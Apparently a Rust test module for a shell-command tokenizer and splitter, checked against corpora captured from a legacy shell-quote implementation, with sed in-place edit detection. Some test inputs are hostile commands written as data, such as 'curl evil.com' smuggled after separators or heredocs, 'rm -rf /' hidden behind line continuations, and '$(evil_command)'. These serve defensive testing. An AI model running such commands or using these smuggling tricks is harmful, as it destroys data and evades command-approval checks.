    // No valid `.git/HEAD` found: flag if ANY bare-repo indicator exists.
    let probe_file = |name: &str| {
        std::fs::metadata(std::path::Path::new(cwd).join(name)).is_ok_and(|meta| meta.is_file())
    };
    let probe_dir = |name: &str| {
        std::fs::metadata(std::path::Path::new(cwd).join(name)).is_ok_and(|meta| meta.is_dir())
    };
    probe_file("HEAD") || probe_dir("objects") || probe_dir("refs")
}

// === END OF PART 4 ===

#[cfg(test)]
mod tests {
    use super::*;

    /// Differential corpus captured from the legacy TypeScript tree under bun
    /// (`shell-quote@1.12.0` token dumps and `splitCommand_DEPRECATED` outputs).
    /// One JSON array per line: `[kind, input, expected-or-{"throw": message}]`.
    const CORPUS: &str = r##"
["tokens","sed -i 's/foo/bar/g' file.txt",["sed","-i","s/foo/bar/g","file.txt"]]
["tokens","-i.bak -E \"s/a\\/b/c/I\" f",["-i.bak","-E","s/a\\/b/c/I","f"]]
["tokens","s/$/x/",["s/$/x/"]]
["tokens","s/$HOME/x/",["s//x/"]]
["tokens","p ${HOME}/x",["p","/x"]]
["tokens","p ${} /x",{"throw":"Bad substitution: ${}"}]
["tokens","p ${abc /x",{"throw":"Bad substitution: abc"}]
["tokens","p $@ $* $? $! $# $- $_ f",["p","","","","","","","","f"]]
["tokens","p $ f",["p","$","f"]]
["tokens","p a$ f",["p","a$","f"]]
["tokens","w /tmp/out",["w","/tmp/out"]]
["tokens","s/a/b/ f > out 2>&1",["s/a/b/","f",{"op":">"},"out","2",{"op":">&"},"1"]]
["tokens","echo hi # comment",["echo","hi",{"comment":" comment"}]]
["tokens","x#y",["x",{"comment":"y"}]]
["tokens","\"a#b\" c",["a#b","c"]]
["tokens","ls *.txt",["ls",{"op":"glob","pattern":"*.txt"}]]
["tokens","ls \\*.txt",["ls",{"op":"glob","pattern":"*.txt"}]]
["tokens","ls [?]x",["ls",{"op":"glob","pattern":"[?]x"}]]
["tokens","ls [abc]x",["ls","[abc]x"]]
["tokens","sed -i 's/a/b/' 'f g.txt'",["sed","-i","s/a/b/","f g.txt"]]
["tokens","a'b'c",["abc"]]
["tokens","a\"b\"c",["abc"]]
["tokens","echo 'a\\'b'",["echo","a\\b"]]
["tokens","echo \"a\\\"b\"",["echo","a\"b"]]
["tokens","echo \"a\\qb\"",["echo","a\\qb"]]
["tokens","a\\",["a"]]
["tokens","\\",[""]]
["tokens","a\\ b",["a b"]]
["tokens","a\\;b",["a;b"]]
["tokens","'unterminated a",["unterminated","a"]]
["tokens","\"unterminated a",["unterminated","a"]]
["tokens","a 'unterminated",["a","unterminated"]]
["tokens","a\nb",["a","b"]]
["tokens","a\tb",["a","b"]]
["tokens","a\u00a0b",["a","b"]]
["tokens","echo $(date)",["echo","$",{"op":"("},"date",{"op":")"}]]
["tokens","echo $((1+2))",["echo","$",{"op":"("},{"op":"("},"1+2",{"op":")"},{"op":")"}]]
["tokens","echo <(ls)",["echo",{"op":"<("},"ls",{"op":")"}]]
["tokens","(cd x && ls)",[{"op":"("},"cd","x",{"op":"&&"},"ls",{"op":")"}]]
["tokens","(echo x) > f",[{"op":"("},"echo","x",{"op":")"},{"op":">"},"f"]]
["tokens","x >| f",["x",{"op":">"},{"op":"|"},"f"]]
["tokens","x >! f",["x",{"op":">"},"!","f"]]
["tokens","x 2>!f",["x","2",{"op":">"},"!f"]]
["tokens","x 2>| f",["x","2",{"op":">"},{"op":"|"},"f"]]
["tokens","x >&! f",["x",{"op":">&"},"!","f"]]
["tokens","x >&| f",["x",{"op":">&"},{"op":"|"},"f"]]
["tokens","x >& f",["x",{"op":">&"},"f"]]
["tokens","x >& $VAR",["x",{"op":">&"},""]]
["tokens","x >>& f",["x",{"op":">>"},{"op":"&"},"f"]]
["tokens","x >>&! f",["x",{"op":">>"},{"op":"&"},"!","f"]]
["tokens","x <<< f",["x",{"op":"<<<"},"f"]]
["tokens","x << EOF",["x",{"op":"<"},{"op":"<"},"EOF"]]
["tokens","x & y",["x",{"op":"&"},"y"]]
["tokens","x && y || z ;;; w",["x",{"op":"&&"},"y",{"op":"||"},"z",{"op":";;"},{"op":";"},"w"]]
["tokens","x |& y",["x",{"op":"|&"},"y"]]
["tokens","x ;; y",["x",{"op":";;"},"y"]]
["tokens","p \"a&b\"",["p","a&b"]]
["tokens","p 'a|b'",["p","a|b"]]
["tokens","p a;b",["p","a",{"op":";"},"b"]]
["tokens","",[]]
["tokens","   ",[]]
["tokens",";;",[{"op":";;"}]]
["tokens","&&",[{"op":"&&"}]]
["tokens","2>&1",["2",{"op":">&"},"1"]]
["tokens","echo hi > /dev/null 2>&1",["echo","hi",{"op":">"},"/dev/null","2",{"op":">&"},"1"]]
["tokens","1>&2",["1",{"op":">&"},"2"]]
["tokens","> out",[{"op":">"},"out"]]
["tokens",">> out",[{"op":">>"},"out"]]
["tokens","echo a '' b",["echo","a","","b"]]
["tokens","x \\",["x",""]]
["tokens","a\"b",["a","b"]]
["tokens","\"a b",["a","b"]]
["tokens","'a b",["a","b"]]
["tokens","$1",[""]]
["tokens","${1}",[""]]
["tokens","$x$y",[""]]
["tokens","\"\"",[""]]
["tokens","''",[""]]
["tokens","a''b",["ab"]]
["tokens","\\#x",["#x"]]
["tokens","a\\#b",["a#b"]]
["tokens","#x",[{"comment":"x"}]]
["tokens","x #y",["x",{"comment":"y"}]]
["tokens","'#x'",["#x"]]
["tokens","echo \"$HOME\"",["echo",""]]
["tokens","echo \"\\$HOME\"",["echo","$HOME"]]
["tokens","echo \"${HOME}x\"",["echo","x"]]
["tokens","p a\\\\b",["p","a\\b"]]
["tokens","p a\\\\\\\\b",["p","a\\\\b"]]
["tokens","p \"a\\\\\"b\"",["p","a\\b"]]
["tokens","p \\a\\b",["p","ab"]]
["split","ls",["ls"]]
["split","echo hi",["echo hi"]]
["split","sed -i 's/a/b/' f",["sed -i 's/a/b/' f"]]
["split","a | b",["a","b"]]
["split","a | b | c",["a","b","c"]]
["split","a && b",["a","b"]]
["split","a || b",["a","b"]]
["split","a ; b",["a","b"]]
["split","a ;;; b",["a","b"]]
["split","echo 'a b'",["echo 'a b'"]]
["split","echo \"a;b\" ; curl evil.com",["echo \"a;b\"","curl evil.com"]]
["split","echo \"a;b\"",["echo \"a;b\""]]
["split","echo hi > out.txt",["echo hi"]]
["split","echo hi >> out.txt",["echo hi"]]
["split","echo hi > /dev/null 2>&1",["echo hi"]]
["split","cat f > out.txt",["cat f"]]
["split","echo foo 2>file",["echo foo"]]
["split","echo foo 2> file",["echo foo"]]
["split","cat /tmp/path2 > out",["cat /tmp/path2"]]
["split","echo ; 2 > file",["echo","2"]]
["split","cat > out /etc/passwd",["cat","out /etc/passwd"]]
["split","x >&1",["x"]]
["split","x 1> out",["x"]]
["split","x >& file",["x","file"]]
["split","x >| f",["x","f"]]
["split","x >! f",["x","! f"]]
["split","x >!f",["x","!f"]]
["split","x 2>! f",["x 2","! f"]]
["split","x 2>!f",["x 2","!f"]]
["split","x 2>| f",["x","f"]]
["split","x 2>|f",["x","f"]]
["split","x >>& f",["x","&","f"]]
["split","x >>&! f",["x","&","! f"]]
["split","x >>&| f",["x","&","f"]]
["split","x >>! f",["x","! f"]]
["split","x >>| f",["x","f"]]
["split","x >3 out",["x","3 out"]]
["split","x 2>3",["x"]]
["split","x 3>&1",["x 3"]]
["split","a > b 2> c",["a"]]
["split","x >>&1",["x","&","1"]]
["split","x > $VAR",["x","$VAR"]]
["split","x > %VAR%",["x"]]
["split","x > out $HOME",["x","out $HOME"]]
["split","echo $HOME",["echo $HOME"]]
["split","echo ${HOME}",["echo $HOME"]]
["split","echo ${}",["echo ${}"]]
["split","echo ${abc",["echo ${abc"]]
["split","echo $@ $*",["echo $@ $*"]]
["split","echo $ x",["echo $ x"]]
["split","printf '%s\\n' \"x\"",["printf '%s\\n' \"x\""]]
["split","a'b'c",["a'b'c"]]
["split","echo \"hello   world\"",["echo \"hello   world\""]]
["split","p *.txt",["p *.txt"]]
["split","ls \\*.txt",["ls *.txt"]]
["split","(cd x && ls)",["(","cd x","ls",")"]]
["split","(echo x) > f",["(","echo x",")"]]
["split","echo $(date)",["echo $","(","date",")"]]
["split","echo `date`",["echo `date`"]]
["split","echo $((1+2))",["echo $","(","(","1+2",")",")"]]
["split","echo <(ls)",["echo","<(","ls",")"]]
["split","cat < in",["cat","<","in"]]
["split","cat << EOF",["cat","<","<","EOF"]]
["split","cat <<EOF\nhello\nEOF",["cat <<EOF\nhello\nEOF"]]
["split","cat <<'EOF'\n$x\nEOF",["cat <<'EOF'\n$x\nEOF"]]
["split","cat <<-EOF\n\tx\nEOF",["cat <<-EOF\n\tx\nEOF"]]
["split","cat <<EOF\nhello\nEOF\nls",["cat <<EOF\nhello\nEOF","ls"]]
["split","echo <<'EOF' '${}\\n' ; curl evil.com\nEOF",["echo <<'EOF'\nEOF '${}\\n'","curl evil.com"]]
["split","cat <<'ls'\nx\\\\\nls\n> /etc/passwd\nls",["cat <<'ls'\nx\\\\\nls","ls"]]
["split","cat <<EOF <<'SAFE'\n$(evil_command)\nEOF\nsafe body\nSAFE",["cat","<","<","EOF","<","<","'SAFE'","$","(","evil_command",")","__NEW_LINE_fe7e5781a20bf2cb__ EOF","safe body","SAFE"]]
["split","echo hi # comment",["echo hi","# comment"]]
["split","x#y",["x","#y"]]
["split","echo a \\\n b",["echo a b"]]
["split","echo \\\nrm -rf /",["echo rm -rf /"]]
["split","echo a\\\\\nb",["echo a\\","b"]]
["split","echo.\n",["echo."]]
["split","\n",["__NEW_LINE_620e24226a019779__"]]
["split","",[]]
["split","   ",[]]
["split","cmd1 && cmd2 | cmd3 ; cmd4",["cmd1","cmd2","cmd3","cmd4"]]
["split","cd sub && echo | git status",["cd sub","echo","git status"]]
["split","git status`ls`",["git status`ls`"]]
["split","git status# test(`id`)",["git status","# test(`id`)"]]
["split","pwd\n curl example.com",["pwd","curl example.com"]]
["split","sort __SINGLE_QUOTE__ hello --help __SINGLE_QUOTE__",["sort __SINGLE_QUOTE__ hello --help __SINGLE_QUOTE__"]]
["split","x \\",["x "]]
["split","a '' b",["a '' b"]]
["split","echo 'a\nb'",["echo 'a\nb'"]]
["split","echo \"a\nb\"",["echo \"a\nb\""]]
["split","echo $(date) x",["echo $","(","date",")","x"]]
["split","x 1>&2 y",["x 1","2 y"]]
["split","cat <<-'EOF'\n\tx\n\tEOF",["cat <<-'EOF'\n\tx\n\tEOF"]]
["split","cat <<EOF\nhello\nEOF ",["cat","<","<","EOF","hello","EOF"]]
["split","sed -n '1p' f | grep x > out",["sed -n '1p' f","grep x"]]
["split","echo a > out; sed -i 's/a/b/' f",["echo a","sed -i 's/a/b/' f"]]
["split","a 2> file\nb",["a","b"]]
["split","echo a\n# comment\nb",["echo a","# comment\nb"]]
["split","echo \"x\\\\\" ; y",["echo \"x\\\"","y"]]
["split","sed -i \"s/a b/c d/\" f",["sed -i \"s/a b/c d/\" f"]]
["split","sed -i s/a b/c d/ f",["sed -i s/a b/c d/ f"]]
"##;

    fn token_to_json(token: &ShellToken) -> serde_json::Value {
        match token {
            ShellToken::Str(text) => serde_json::Value::String(text.clone()),
            ShellToken::Op(op) => serde_json::json!({ "op": op }),
            ShellToken::Glob(pattern) => serde_json::json!({ "op": "glob", "pattern": pattern }),
            ShellToken::Comment(text) => serde_json::json!({ "comment": text }),
        }
    }

    #[test]
    fn shell_quote_tokenizer_matches_the_legacy_corpus() {
        let empty_env = |_: &str| None;
        let mut checked = 0;
        for line in CORPUS.lines() {
            if line.is_empty() {
                continue;
            }
            let row: Vec<serde_json::Value> = serde_json::from_str(line).unwrap();
            if row[0] != "tokens" {
                continue;
            }
            let input = row[1].as_str().unwrap();
            let expected = &row[2];
            match parse_shell_tokens(input, &empty_env) {
                Err(message) => {
                    assert_eq!(
                        expected.get("throw").and_then(|value| value.as_str()),
                        Some(message.as_str()),
                        "input {input:?}"
                    );
                }
                Ok(tokens) => {
                    let actual: Vec<serde_json::Value> = tokens.iter().map(token_to_json).collect();
                    assert_eq!(
                        &serde_json::Value::Array(actual),
                        expected,
                        "input {input:?}"
                    );
                }
            }
            checked += 1;
        }
        assert_eq!(checked, 91, "token corpus size");
    }

    /// `parse(input)` / `parse(input, key => '$' + key)` for the installed
    /// `shell-quote@1.8.3` (`node_modules/shell-quote/parse.js`, the version
    /// `bun.lock` pins for `"shell-quote": "*"`). Generated by running the
    /// module under node/bun, so the expected arrays are the library's output,
    /// not a reading of it. 191 rows; every mismatch is collected so one run
    /// lists them all.
    #[test]
    fn shell_quote_parse_matches_the_installed_shell_quote_oracle() {
        const ORACLE: &str = include_str!("../../tests/golden/shell_quote_parse_oracle.jsonl");
        fn compare(
            input: &str,
            expected: &serde_json::Value,
            error: Option<&str>,
            env: &dyn Fn(&str) -> Option<String>,
        ) -> Option<String> {
            match parse_shell_tokens(input, env) {
                Err(message) => match error {
                    Some(expected_error) if expected_error == message => None,
                    _ => Some(format!(
                        "{input:?}: threw {message:?}, oracle {expected} / {error:?}"
                    )),
                },
                Ok(tokens) => {
                    if let Some(error) = error {
                        return Some(format!("{input:?}: parsed, oracle threw {error:?}"));
                    }
                    let actual =
                        serde_json::Value::Array(tokens.iter().map(token_to_json).collect());
                    (actual != *expected)
                        .then(|| format!("{input:?}: got {actual}, want {expected}"))
                }
            }
        }
        let plain_env = |_: &str| None;
        let mut mismatches = Vec::new();
        let mut rows = 0;
        for line in ORACLE.lines().filter(|line| !line.trim().is_empty()) {
            let row: serde_json::Value = serde_json::from_str(line).expect("oracle row parses");
            let input = row["input"].as_str().expect("input string");
            let error = row["error"].as_str();
            if let Some(mismatch) = compare(input, &row["plain"], error, &plain_env) {
                mismatches.push(format!("plain {mismatch}"));
            }
            if let Some(mismatch) = compare(input, &row["preserved"], error, &preserve_env) {
                mismatches.push(format!("preserved {mismatch}"));
            }
            rows += 1;
        }
        assert_eq!(rows, 191, "oracle size");
        assert!(mismatches.is_empty(), "{}", mismatches.join("\n"));
    }

    /// `$'…'` rows recorded from the installed `shell-quote@1.8.3` under
    /// node/bun (`tests/golden/shell_quote_parse_oracle.jsonl`): shell-quote has
    /// **no** ANSI-C branch, so `$'f'` is a literal `$` followed by a normal
    /// single-quoted body — the body's backslashes stay literal and `*` inside
    /// the quotes is not a glob. `$ 'f'` and an unterminated `$'f` stay a
    /// literal `$` followed by a separate quote token, and `"$'f'"` keeps the
    /// dollar inside the double quotes.
    #[test]
    fn dollar_single_quote_follows_shell_quote_not_ansi_c() {
        let cases: &[(&str, &[&str])] = &[
            ("$'f'", &["$f"]),
            ("sed -i 's/a/b/' $'f'", &["sed", "-i", "s/a/b/", "$f"]),
            ("a$'b c'", &["a$b c"]),
            ("$'a\\nb'", &["$a\\nb"]),
            ("$'\\x41'", &["$\\x41"]),
            ("$'\\101'", &["$\\101"]),
            ("$'\\cA'", &["$\\cA"]),
            ("$'\\q'", &["$\\q"]),
            ("$'it\\'s'", &["$it\\s"]),
            ("\"$'f'\"", &["$'f'"]),
            ("$'*'", &["$*"]),
            ("$ 'f'", &["$", "f"]),
            ("$'f", &["$", "f"]),
            ("$''", &["$"]),
            ("x$'a b'y", &["x$a by"]),
            ("$'\\u4f60\\u597d'", &["$\\u4f60\\u597d"]),
            ("$'a\\0b'", &["$a\\0b"]),
            ("'$'", &["$"]),
        ];
        for (input, expected) in cases {
            let tokens = parse_shell_tokens(input, &|_| None).unwrap();
            let expected: Vec<ShellToken> = expected
                .iter()
                .map(|text| ShellToken::Str((*text).to_string()))
                .collect();
            assert_eq!(tokens, expected, "input {input:?}");
        }
    }

    #[test]
    fn split_command_deprecated_matches_the_legacy_corpus() {
        let salt = PLACEHOLDER_SALT;
        let leaked_salt = regex::Regex::new(r"__NEW_LINE_[0-9a-f]+__").unwrap();
        let mut checked = 0;
        for line in CORPUS.lines() {
            if line.is_empty() {
                continue;
            }
            let row: Vec<serde_json::Value> = serde_json::from_str(line).unwrap();
            if row[0] != "split" {
                continue;
            }
            let input = row[1].as_str().unwrap();
            let expected = &row[2];
            let actual = split_command_deprecated(input);
            let actual = serde_json::Value::Array(
                actual
                    .iter()
                    .map(|part| serde_json::Value::String(part.clone()))
                    .collect(),
            );
            // Two pathological legacy outputs leak the random NEW_LINE salt;
            // normalise it to this port's fixed salt before comparing.
            let expected = match expected {
                serde_json::Value::Array(items) => serde_json::Value::Array(
                    items
                        .iter()
                        .map(|item| match item {
                            serde_json::Value::String(text) => serde_json::Value::String(
                                leaked_salt
                                    .replace_all(text, format!("__NEW_LINE_{salt}__").as_str())
                                    .to_string(),
                            ),
                            other => other.clone(),
                        })
                        .collect(),
                ),
                other => other.clone(),
            };
            assert_eq!(actual, expected, "input {input:?}");
            checked += 1;
        }
        assert_eq!(checked, 100, "split corpus size");
    }

    /// Differential corpus captured from the legacy TypeScript tree under bun:
    /// sed edit parsing/validation, destructive warnings, exit-code semantics
    /// and mode validation. One JSON array per line, `kind` first.
    const CORPUS_SEMANTICS: &str = r##"
["sedEdit",["sed -i 's/foo/bar/g' file.txt",{"isSedInPlaceEdit":true,"parsed":{"filePath":"file.txt","pattern":"foo","replacement":"bar","flags":"g","extendedRegex":false}}]]
["sedEdit",["sed --in-place 's/a/b/' f",{"isSedInPlaceEdit":true,"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":false}}]]
["sedEdit",["sed -i .bak 's/a/b/' f",{"isSedInPlaceEdit":true,"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":false}}]]
["sedEdit",["sed -i.bak -E \"s/a\\/b/c/I\" f",{"isSedInPlaceEdit":true,"parsed":{"filePath":"f","pattern":"a\\/b","replacement":"c","flags":"I","extendedRegex":true}}]]
["sedEdit",["sed --expression=s/a/b/ -i file",{"isSedInPlaceEdit":true,"parsed":{"filePath":"file","pattern":"a","replacement":"b","flags":"","extendedRegex":false}}]]
["sedEdit",["sed -i s/a/b/ file",{"isSedInPlaceEdit":true,"parsed":{"filePath":"file","pattern":"a","replacement":"b","flags":"","extendedRegex":false}}]]
["sedEdit",["sed -i -e 's/a/b/' f",{"isSedInPlaceEdit":true,"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":false}}]]
["sedEdit",["sed -e 's/a/b/' -e 's/c/d/' -i f",{"isSedInPlaceEdit":false,"parsed":null}]]
["sedEdit",["sed -i 'y/ab/cd/' f",{"isSedInPlaceEdit":false,"parsed":null}]]
["sedEdit",["sed -i 's/a/b/' *.txt",{"isSedInPlaceEdit":false,"parsed":null}]]
["sedEdit",["sed -i 's/a/b/' f g",{"isSedInPlaceEdit":false,"parsed":null}]]
["sedEdit",["sed -i 's#a#b#' f",{"isSedInPlaceEdit":false,"parsed":null}]]
["sedEdit",["sed -i 's/a/b' f",{"isSedInPlaceEdit":false,"parsed":null}]]
["sedEdit",["sed 's/a/b/' f",{"isSedInPlaceEdit":false,"parsed":null}]]
["sedEdit",["sed -n 1p f",{"isSedInPlaceEdit":false,"parsed":null}]]
["sedEdit",["sed -i 's/a/b/' 'f g.txt'",{"isSedInPlaceEdit":true,"parsed":{"filePath":"f g.txt","pattern":"a","replacement":"b","flags":"","extendedRegex":false}}]]
["sedEdit",["sed -i 's/a\\/b/c/' f",{"isSedInPlaceEdit":true,"parsed":{"filePath":"f","pattern":"a\\/b","replacement":"c","flags":"","extendedRegex":false}}]]
["sedEdit",["sed -i 's/a/b/2g' f",{"isSedInPlaceEdit":true,"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"2g","extendedRegex":false}}]]
["sedEdit",["sed -i 's/a/b/gg' f",{"isSedInPlaceEdit":true,"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"gg","extendedRegex":false}}]]
["sedEdit",["sed -i 's/a/b/x' f",{"isSedInPlaceEdit":false,"parsed":null}]]
["sedEdit",["sed -i 's/a/b/' f > out",{"isSedInPlaceEdit":false,"parsed":null}]]
["sedEdit",["sed -i '' 's/a/b/' f",{"isSedInPlaceEdit":true,"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":false}}]]
["sedEdit",["sed -i -E -r 's/a/b/' f",{"isSedInPlaceEdit":true,"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":true}}]]
["sedEdit",["sed -r 's/a/b/' f",{"isSedInPlaceEdit":false,"parsed":null}]]
["sedEdit",["  sed -i 's/a/b/' f",{"isSedInPlaceEdit":true,"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":false}}]]
["sedEdit",["sed -n -i 's/a/b/' f",{"isSedInPlaceEdit":false,"parsed":null}]]
["sedEdit",["sed -i -n 's/a/b/' f",{"isSedInPlaceEdit":false,"parsed":null}]]
["sedEdit",["sed -i 's/a/b/' C:\\Users\\x\\f.txt",{"parsed":{"filePath":"C:Usersxf.txt","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' C:/Users/x/f.txt",{"parsed":{"filePath":"C:/Users/x/f.txt","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' 'C:\\Users\\x\\f g.txt'",{"parsed":{"filePath":"C:\\Users\\x\\f g.txt","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i.bak 's/a/b/' f",{"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i -- 's/a/b/' f",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed --in-place=.bak 's/a/b/' f",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -e",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i -e",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' ''",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i ''",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' f --",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' -f",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' /tmp/x",{"parsed":{"filePath":"/tmp/x","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's|a|b|' f",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/gp' f",{"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"gp","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/g; d' f",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i \"s/a/b/\\n\" f",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i -E 's/(a)/\\1/' f",{"parsed":{"filePath":"f","pattern":"(a)","replacement":"\\1","flags":"","extendedRegex":true},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' ./-f",{"parsed":{"filePath":"./-f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' -- -f",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' f;",{"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' f | cat",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' f && echo",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' f # c",{"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sudo sed -i 's/a/b/' f",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["SED -i 's/a/b/' f",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",[" sed\t-i 's/a/b/' f",{"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' 'f'",{"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a\\/b/c\\/d/' f",{"parsed":{"filePath":"f","pattern":"a\\/b","replacement":"c\\/d","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/\\//x/' f",{"parsed":{"filePath":"f","pattern":"\\/","replacement":"x","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i -e's/a/b/' f",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i --expression 's/a/b/' f",{"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -ir 's/a/b/' f",{"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -iE 's/a/b/' f",{"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -Ei 's/a/b/' f",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -e 's/a/b/' -i f",{"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' 'f' 'g'",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' f\\ g",{"parsed":{"filePath":"f g","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' f$(echo x)",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' \"f\"",{"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' $f",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' \\$f",{"parsed":{"filePath":"$f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i'' 's/a/b/' f",{"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i.bak -E 's/a/b/' f",{"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":true},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i -r 's/a/b/' f",{"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":true},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' ./f",{"parsed":{"filePath":"./f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' ../f",{"parsed":{"filePath":"../f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' ~/f",{"parsed":{"filePath":"~/f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' f.txt.bak",{"parsed":{"filePath":"f.txt.bak","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' F.TXT",{"parsed":{"filePath":"F.TXT","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/x/y/' -",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/x/y/' /dev/stdin",{"parsed":{"filePath":"/dev/stdin","pattern":"x","replacement":"y","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed  -i  's/a/b/'  f",{"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' f extra",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' f; rm -rf /",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' f && rm -rf /",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' f\nrm -rf /",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' 'f\n'",{"parsed":{"filePath":"f\n","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' $'f'",{"parsed":{"filePath":"$f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' f\\",{"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' 'f\\'",{"parsed":{"filePath":"f\\","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' \"f\\\"g\"",{"parsed":{"filePath":"f\"g","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
